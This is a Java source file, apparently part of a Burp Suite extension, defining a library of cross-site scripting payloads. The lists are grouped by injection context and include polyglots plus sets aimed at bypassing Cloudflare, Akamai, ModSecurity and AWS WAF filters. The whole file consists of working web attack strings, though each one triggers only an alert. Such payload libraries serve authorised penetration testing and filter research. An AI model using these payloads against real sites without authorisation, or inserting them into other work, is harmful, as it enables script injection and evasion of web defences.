package com.xsshunts.burp.payloads;

import java.util.List;
import java.util.ArrayList;

/**
 * Curated XSS bypass payload library, ported from the xsshunts tool
 * (publicly disclosed vectors from X/Twitter and GitHub researchers).
 */
public final class PayloadLibrary {

    private PayloadLibrary() {}

    /** Primary dialog-verified bypass payloads (html context). */
    public static List<String> bypassPayloads() {
        List<String> list = new ArrayList<>();
        list.add("<script>alert(1)</script>");
        list.add("<svg><animate onbegin=alert(1) attributeName=x dur=1s>");
        list.add("<svg><discard onbegin=alert(1)></svg>");
        list.add("<svg><set onbegin=alert(1) attributeName=x></svg>");
        list.add("<style>@keyframes x{}</style><xss style=\"animation-name:x\" onanimationstart=\"alert(1)\"></xss>");
        list.add("<iframe srcdoc=\"&lt;script&gt;alert(1)&lt;/script&gt;\"></iframe>");
        list.add("<details open ontoggle=alert(1)>");
        list.add("<marquee onstart=alert(1)>");
        list.add("<input autofocus onfocus=alert(1)>");
        list.add("<svg><script>alert&#40;1&#41;</script></svg>");
        list.add("<script>\\u0061lert(1)</script>");
        list.add("<xss onafterscriptexecute=alert(1)><script>1</script>");
        list.add("<video><source onerror=alert(1)>");
        list.add("<audio src=x onerror=alert(1)>");
        list.add("<svg><animateTransform onbegin=alert(1) attributeName=transform dur=1s>");
        return list;
    }

    /** Context breakouts (attr / js / url). */
    public static List<String> contextPayloads() {
        List<String> list = new ArrayList<>();
        list.add("\"><svg onload=alert(1)>");
        list.add("'><svg onload=alert(1)>");
        list.add("\"><img src=x onerror=alert(1)>");
        list.add("</script><svg onload=alert(1)>");
        list.add("</title><svg onload=alert(1)>");
        list.add("</textarea><svg onload=alert(1)>");
        list.add("';alert(1)//");
        list.add("\";alert(1)//");
        list.add("-alert(1)-");
        list.add("javascript:alert(1)");
        list.add("<svg><script>alert&#40;1&#41;</script></svg>");
        list.add("<img src=x onerror=alert`1`>");
        return list;
    }

    /** Universal polyglots (reflection canaries). */
    public static List<String> polyglots() {
        List<String> list = new ArrayList<>();
        list.add("javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/-/+/onmouseover=1/+/[*/[]/+alert(1)//'>");
        list.add("jaVasCript:/*-/*`/*\\`/*'/*\"/**/( /* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--></image>");
        list.add("\"><svg onload=alert(1)>;x");
        return list;
    }

    /** SMIL vectors specifically documented against Cloudflare-style filters. */
    public static List<String> cloudflarePayloads() {
        List<String> list = new ArrayList<>();
        list.add("<svg><animate onbegin=alert(1) attributeName=x dur=1s>");
        list.add("<svg><animate xlink:href=#x attributeName=href values=javascript:alert(1) /><a id=x><rect width=100 height=100 /></a>");
        list.add("<svg><discard onbegin=alert(1)></svg>");
        return list;
    }

    /** Slash-separated href vectors documented against Akamai-style filters. */
    public static List<String> akamaiPayloads() {
        List<String> list = new ArrayList<>();
        list.add("<a/href=\"jAvAsCrIpT:alert(1)\">x</a>");
        list.add("<a href=\"jAvascript&#58;alert(1)\">x</a>");
        list.add("<script>\\u0061lert(1)</script>");
        return list;
    }

    /** Nesting/splitting vectors documented against ModSecurity-style rules. */
    public static List<String> modSecurityPayloads() {
        List<String> list = new ArrayList<>();
        list.add("<<script>alert(1)//<</script>");
        list.add("<scr<script>ipt>alert(1)</scr</script>ipt>");
        list.add("<img src=x onerror=alert&#40;1&#41;>");
        return list;
    }

    /** AWS WAF vectors (double URL-encoding). */
    public static List<String> awsPayloads() {
        List<String> list = new ArrayList<>();
        list.add("%253Csvg%2520onload%253Dalert%25281%2529%253E");
        list.add("<script>\\u0061lert(1)</script>");
        list.add("<img%20src%3dx%20onerror%3dalert(1)>");
        return list;
    }

    /** All payloads combined, deduplicated, preserving order. */
    public static List<String> allPayloads() {
        List<String> out = new ArrayList<>();
        appendAll(out, bypassPayloads());
        appendAll(out, contextPayloads());
        appendAll(out, polyglots());
        appendAll(out, cloudflarePayloads());
        appendAll(out, akamaiPayloads());
        appendAll(out, modSecurityPayloads());
        appendAll(out, awsPayloads());
        return out;
    }

    private static void appendAll(List<String> out, List<String> add) {
        for (String s : add) {
            if (!out.contains(s)) {
                out.add(s);
            }
        }
    }
}
